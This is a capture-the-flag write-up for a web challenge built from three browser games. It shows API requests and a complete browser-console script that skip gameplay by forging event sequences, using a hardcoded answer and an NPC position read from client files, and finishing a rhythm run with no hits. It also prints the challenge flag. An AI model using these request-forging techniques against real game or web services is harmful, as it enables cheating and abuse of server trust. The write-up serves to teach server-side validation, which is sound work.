# Triple Threat

**Challenge:** Triple Threat  
**URL:** https://games.isdf.tech  
**Flag:** `BYPASS_CTF{thr33_g4m3s_0n3_cr0wn_15df}`  
**Category:** Web / Game Hacking  
**Event:** Bypass CTF — ISDF, AIT Pune

---

## Overview

Triple Threat presents three arcade games that must be cleared in sequence: **Buggy Racing → Ravi Follows → Rhythm Master**. The flag assembles only after all three are beaten. The challenge description claims "no shortcuts, nothing to inspect but your own skill" — but every game communicates with a server-side API that can be called directly, bypassing the actual gameplay entirely.

The gauntlet page is a Next.js app at `/gauntlet`. Each game loads in an iframe (same origin), and completion state is tracked server-side at:

```
GET /api/gauntlet/state
→ {"authed":true,"racing":false,"ravi":false,"rhythm":false,"all":false,"flag":null}
```

When all three are `true`, the `flag` field populates.

---

## Game 1: Buggy Racing

### Recon

The racing game loads from `/racing/index.html` with its main JS bundle at `/racing/assets/index-mzp3Ow_1.js`. Searching the bundle for `postMessage` reveals the win condition:

```javascript
n.phase === `won` && window.parent.postMessage({type: `racing:complete`}, location.origin)
```

The game flow uses a session-based API:

| Endpoint | Purpose |
|---|---|
| `POST /api/racing/start` | Create session (`{restart: true}`) |
| `POST /api/racing/input` | Send game event (`{sessionId, revision, batchId, event}`) |

Events progress through phases: `approach → racing → checkpoint → won`.

### Exploit

The server accepts events without validating that any actual driving occurred — it only checks the event sequence:

```javascript
// 1. Start session
POST /api/racing/start
Body: {"restart": true}
→ {"sessionId":"<uuid>","revision":0,"phase":"approach"}

// 2. Send start event
POST /api/racing/input
Body: {"sessionId":"<uuid>","revision":0,"batchId":"<uuid>","event":"start"}
→ {"revision":1,"phase":"racing"}

// 3. Send checkpoint event
POST /api/racing/input
Body: {"sessionId":"<uuid>","revision":1,"batchId":"<uuid>","event":"checkpoint"}
→ {"revision":2,"phase":"checkpoint"}

// 4. Send finish event
POST /api/racing/input
Body: {"sessionId":"<uuid>","revision":2,"batchId":"<uuid>","event":"finish"}
→ {"revision":3,"phase":"won","timeMs":8368,"score":1500}
```

**Vulnerability:** No physics/position validation. The server is a pure state machine that only checks event ordering.

---

## Game 2: Ravi Follows

### Recon

A first-person horror game at `/ravi-follows/index.html`. The objective: find Ravi Kishan, press E, and ask "the right question."

**Key source files:**

- `game.js` — main game loop, interaction system
- `state.js` — game state and action validation
- `crackhunt.js` — server API wrapper

The correct answer is hardcoded in `state.js`:

```javascript
case 'ask':
    return /neet/i.test(value || '') ? 'correct' : 'wrong';
```

Any input containing "neet" (case-insensitive) wins.

Ravi's position comes from `scene.json`, node ID 3838:

```json
{
  "id": 3838,
  "name": "GuardKishan",
  "p": [1.223, 1.475, 25.403]
}
```

The API:

| Endpoint | Purpose |
|---|---|
| `POST /api/ravi/start` | Create session (`{resume: false}`) |
| `POST /api/ravi/event` | Send event (`{sessionId, revision, batchId, event, position, answer}`) |

### Exploit

The server validates two things:
1. **Player position** — must be near Ravi's coordinates (node 3838)
2. **Rate limiting** — "The route changed too quickly" if called immediately after start

Solution: start session, wait ~5 seconds, then send the question from near Ravi's coordinates:

```javascript
// 1. Start session
POST /api/ravi/start
Body: {"resume": false}
→ {"sessionId":"<uuid>","revision":0,"phase":"playing"}

// 2. Wait 5 seconds, then ask
POST /api/ravi/event
Body: {
    "sessionId": "<uuid>",
    "revision": 0,
    "batchId": "<uuid>",
    "event": "question",
    "position": [1.5, 1.5, 25.0],
    "answer": "neet"
}
→ {"revision":1,"phase":"finished","score":3000}
```

**Vulnerabilities:**
- Answer hardcoded client-side in `state.js` (`/neet/i`)
- Ravi's position readable from `scene.json` (node 3838)
- No actual exploration/gameplay required — just position + answer

---

## Game 3: Rhythm Master

### Recon

A 4-lane rhythm game at `/games/rhythm-master`. The game loads a 211-second music track and spawns 334 notes across 4 lanes.

The API:

| Endpoint | Purpose |
|---|---|
| `POST /api/rhythm/start` | Create session, returns full note chart |
| `POST /api/rhythm/hit` | Register a note hit (`{sessionId, index, lane, eventId}`) |
| `POST /api/rhythm/finish` | Complete the run |
| `POST /api/rhythm/status` | Check progress |

The start response includes the entire chart:

```json
{
  "sessionId": "<uuid>",
  "state": {
    "playAt": 1798314826870,
    "durationMs": 211173,
    "notes": [{"atMs": 2240, "lane": 2}, ...],  // 334 notes
    "hitWindowMs": 220
  }
}
```

Key game description: **"Misses sting but don't end the run."**

### Exploit

The server enforces one real constraint: the finish endpoint only succeeds after the full track duration (`playAt + durationMs`) has elapsed. However, it does NOT require any notes to be hit — 334/334 misses is a valid completion.

```javascript
// 1. Start session
POST /api/rhythm/start
Body: {"retry": false}
→ Session with 334 notes, 211-second track

// 2. Wait 211 seconds (track duration)
// All notes auto-miss — that's fine per the rules

// 3. Finish
POST /api/rhythm/finish
Body: {"sessionId": "<uuid>"}
→ {"state":{"phase":"won","misses":334,"hits":0},"completion":{"success":true,"score":4500}}
```

**Vulnerability:** No minimum hit count or score threshold. The only gate is real-time duration — the server clock must pass `playAt + durationMs`. Misses are explicitly non-fatal by design.

---

## Flag Assembly

After all three games report `won`/`finished`:

```
GET /api/gauntlet/state
→ {
    "racing": true,
    "ravi": true, 
    "rhythm": true,
    "all": true,
    "flag": "BYPASS_CTF{thr33_g4m3s_0n3_cr0wn_15df}"
  }
```

---

## Summary of Vulnerabilities

| Game | Vulnerability | Severity |
|---|---|---|
| Buggy Racing | No physics/position validation on server — pure event state machine | Critical |
| Ravi Follows | Answer hardcoded client-side; NPC position in public `scene.json` | Critical |
| Rhythm Master | No minimum hit threshold; 0/334 hits = valid win | Medium |

### Root Cause

All three games trust the client to enforce gameplay rules. The server validates *sequence* (events in order, track duration elapsed) but not *substance* (actual driving, exploration, or rhythmic accuracy). The APIs are directly callable from the browser console or any HTTP client with valid session cookies.

### Automated Solution (Browser Console)

The entire challenge can be solved with ~15 lines of JavaScript executed in the browser console, plus a ~211-second wait for the rhythm track:

```javascript
// Game 1: Racing
let s = await (await fetch('/api/racing/start',{method:'POST',headers:{'Content-Type':'application/json'},body:'{"restart":true}'})).json();
for (const ev of ['start','checkpoint','finish']) {
  s = await (await fetch('/api/racing/input',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({sessionId:s.sessionId,revision:s.revision,batchId:crypto.randomUUID(),event:ev})})).json();
}

// Game 2: Ravi
let r = await (await fetch('/api/ravi/start',{method:'POST',headers:{'Content-Type':'application/json'},body:'{"resume":false}'})).json();
await new Promise(r=>setTimeout(r,5000));
await fetch('/api/ravi/event',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({sessionId:r.sessionId,revision:0,batchId:crypto.randomUUID(),event:'question',position:[1.5,1.5,25],answer:'neet'})});

// Game 3: Rhythm — start, wait full track, finish
let t = await (await fetch('/api/rhythm/start',{method:'POST',headers:{'Content-Type':'application/json'},body:'{"retry":false}'})).json();
console.log(`Waiting ${t.state.durationMs/1000}s for track to end...`);
await new Promise(r=>setTimeout(r, t.state.durationMs + 2000));
let f = await (await fetch('/api/rhythm/finish',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({sessionId:t.sessionId})})).json();
console.log('Rhythm:', f.completion);

// Get flag
let flag = await (await fetch('/api/gauntlet/state')).json();
console.log('FLAG:', flag.flag);
```
